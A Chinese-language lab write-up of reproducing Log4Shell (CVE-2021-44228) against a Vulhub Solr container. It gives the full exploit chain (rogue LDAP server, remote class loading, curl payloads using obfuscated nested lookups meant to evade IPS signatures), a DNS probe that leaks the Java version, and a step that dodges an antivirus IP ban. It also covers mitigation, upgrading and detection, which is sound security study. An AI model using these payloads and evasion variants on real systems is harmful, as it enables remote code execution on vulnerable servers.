# Log4j2 JNDI 注入（CVE-2021-44228，Log4Shell）

> D15（2026-12-22 ~ 12-23）复现笔记。状态：RCE 已打通（用户亲手发 payload），修复已验证。
> 原始证据在 [raw/](raw/)，索引见 [raw/evidence.md](raw/evidence.md)。

## 1. 环境

| 项 | 值 |
|---|---|
| 靶场 | Vulhub `log4j/CVE-2021-44228`：Apache Solr 8.11.0 |
| 容器 | `cve-2021-44228-solr-1`，宿主端口 `8983`（HTTP）、`5005`（JDWP 调试口，本篇未用） |
| 目标 JDK | OpenJDK **1.8.0_102**（< 8u191，允许 LDAP 远程加载类——利用前提） |
| 目标 Log4j | **2.14.1**（漏洞区间 2.0-beta9 ~ 2.14.1） |
| 攻击机 | Kali `192.168.56.103`，服务：HTTP 8000 + LDAP 1389 |

```bash
cd D:\Dev\vulhub\log4j\CVE-2021-44228 && docker compose up -d
```

Log4j2 是**库**不是服务：任何"把用户可控文本写进日志"的 Java 应用（Solr 的 `action` 参数、常见登录框的用户名字段、HTTP 的 `User-Agent`）都可能是入口。

## 2. 指纹 / 特征

- **应用层**：Java 应用（`Server` 头、`.jsp`、报错栈 `java.`）；本例 Solr `/solr/admin/info/system?wt=json` 直接自报 `solr-spec-version` 和 JVM 版本
- **漏洞特征**：字符串 `${jndi:` 出现在**会被写进日志**的任何输入：URL 参数、`User-Agent`、`X-Forwarded-For`、表单字段
- **变形写法**（绕字面特征）：`${${lower:j}ndi:...}`、`${${lower:j}${lower:n}${lower:d}${lower:i}:...}`、`${j${'n'}di:...}` 等——Log4j 先解析内层 `${...}`，再重扫外层
- **日志侧特征**（SOC 视角）：ERROR/INFO 日志里出现 `${jndi`（解析后原样回显）；同请求 `${` 多层嵌套；目标进程发起异常 LDAP/RMI/DNS 外连
- **探测手法**：`${jndi:dns://${sys:java.version}.你的子域.dnslog.cn/x}` —— lookup 在发起连接**之前**替换，回连地址携带目标信息；配合 dnslog.cn / Burp Collaborator 等平台收记录（注意：这是外网服务）

## 3. 利用（本例全链路）

工具：[Exploit.java](Exploit.java)（`static` 块 `touch /tmp/success`）、[ldap_server.py](ldap_server.py)（最小 LDAP 应答器，回 Reference 指向 codebase）。

```bash
# 1) 编译目标版本字节码（8u102 读不了高版本 class）
javac --release 8 ~/pt/D15/Exploit.java

# 2) 起 HTTP（供目标下载 .class）和 LDAP（应答 JNDI）两个服务
python3 -m http.server 8000 --bind 0.0.0.0 --directory ~/pt/D15
python3 ~/pt/D15/ldap_server.py http://192.168.56.103:8000/ Exploit

# 3) 发 payload（变形嵌套，括号平衡，可过 curl 8.21 检查和 IPS 字面特征）
curl -g -sS --max-time 10 \
  'http://192.168.56.1:8983/solr/admin/cores?action=${${lower:j}ndi:${lower:l}${lower:d}ap://192.168.56.103:1389/a}'

# 4) 验证
docker exec cve-2021-44228-solr-1 ls -la /tmp/success
```

**链路分解**（每步对应证据见 raw/evidence.md）：

1. Solr 把 `action` 的值写进日志 → Log4j2 模式匹配到 `${...}`
2. 非贪心解析：先算内层 `${lower:j}` 等 → 拼回 `${jndi:ldap://...}` → 走 JNDI lookup
3. JNDI 发起 LDAP 连接（BindRequest 原始字节可在监听侧看到）
4. 我们的 LDAP 回 `SearchResultEntry`：`javaCodeBase=http://…:8000/`、`javaFactory=Exploit`
5. 目标从 HTTP 下载 `Exploit.class` → **JDK < 8u191 默认允许远程加载** → 类加载时 `static` 块自动执行
6. `touch /tmp/success` 落地（13:54:10 发包 → 13:54:11 文件出现）

**两个关键坑**：

- **Log4j 括号解析非贪心**：`${jndi:ldap://${sys:java.version}.host/x}` 会在 `${sys:java.version}` 的 `}` 处截断外层，地址切在中间 → JNDI 报错、目标不外连（raw/dns-probe.json）。嵌套必须让内层自身闭合且位于外层重扫位置
- **curl ≥ 8.9（本机 8.21）**：URL 含不平衡 `{}` 时即使 `-g` / 变量传 URL 也会被括号检查拒绝（`curl: (3) nested brace in position 65`，错误码 3 = URL 格式错误）。解法：改用 Python `urllib` 发原文，或用括号平衡的变形

**JDWP 5005 端口**：Vulhub compose 顺带暴露了 Java 调试口，攻击面独立且更直接（可反序列化任意类），本篇不展开。

## 4. 修复

验证过的止血（12-23，`docker-compose.override` 或直接改 compose 加环境变量）：

```yaml
environment:
 - LOG4J_FORMAT_MSG_NO_LOOKUPS=true   # Solr 镜像约定的转换 → -Dlog4j2.formatMsgNoLookups=true
```

- 原理：格式化消息文本时**跳过 lookup 解析**，`${jndi:...}` 作为普通字符串入库
- 验证结果：重发同一变形 payload → 响应仍 400 且 `msg` 原样回显，但**无外连**（LDAP 连接数 0）、`/tmp/success` 未再生成（raw/solr-fixed-rerun.log）
- 局限：只挡"消息内容"里的 lookup；**最终修复始终是升级 Log4j ≥ 2.17.1**（2.15.0 默认禁 JNDI 但有绕过，2.17.0 修 RCE 变体，2.17.1 修 DoS CVE-2021-45105）
- JDK 侧缓解：8u191+ 默认 `com.sun.jndi.ldap.object.trustURLCodebase=false`，远程加载类失效（本例 8u102 无此限制）
- 应急排查：`find / -name "log4j-core*.jar" 2>/dev/null` 找含漏洞版本；WAF/IPS 规则升级到含变形检测

## 5. 检测

- **日志回溯**（历史攻击检测）：在应用/中间件日志里搜 `${jndi:`、`${lower:`、`${${`，注意日志可能记录的是**解析后**字符串（如 `${jndi:ldap://…}`）或**原始**字符串（`${${lower:j}ndi:…}`），两边都要搜
- **流量侧**：请求参数/头里 `jndi` 与 `ldap|rmi|dns` 同现、`{`×2 以上嵌套；不分大小写、考虑 URL 编码
- **主机侧**：Java 进程异常外连 LDAP/RMI 端口（1389/1099 等）、临时目录出现陌生文件、`jndi` 相关 DNS 查询
- **自查资产**：`find / -name "log4j-core*.jar"` + `unzip -p xxx.jar META-INF/MANIFEST.MF | grep -i version`

## 复现时间线

| 时间（北京） | 事件 |
|---|---|
| 12-22 13:14 | 起环境：Solr 8.11.0 容器 + Kali |
| 12-22 13:31 | 首发未变形 payload → **卡巴斯基拦截**（Intrusion.Generic.CVE-2021-44228.a），Kali `.103` 被封 60 分钟 |
| 12-22 13:44 | 宿主侧监听（d15-cb 容器 1389）就绪；Solr→宿主连通 |
| 12-22 13:54 | 变形 payload 触发：nc 收到十几次 LDAP BindRequest 字节（lookup 生效） |
| 12-22 14:0x | 用户给 Kali 临时加 `.104` 绕开封禁；重发变形 payload → 宿主监听收到完整 LDAP 交互 |
| 12-22 下午 | 写 `Exploit.java`/`ldap_server.py`；装 openjdk-21-jdk-headless；本地验证 LDAP 应答格式（Reference 字段正确） |
| 12-23 13:54 | **RCE 打通**：`/tmp/success` 出现在容器内 |
| 12-23 14:10 | `${sys:java.version}` 嵌套探测失败 → 发现非贪心解析规则 |
| 12-23 14:15 | `formatMsgNoLookups` 修复验证：无外连、无落地文件 |
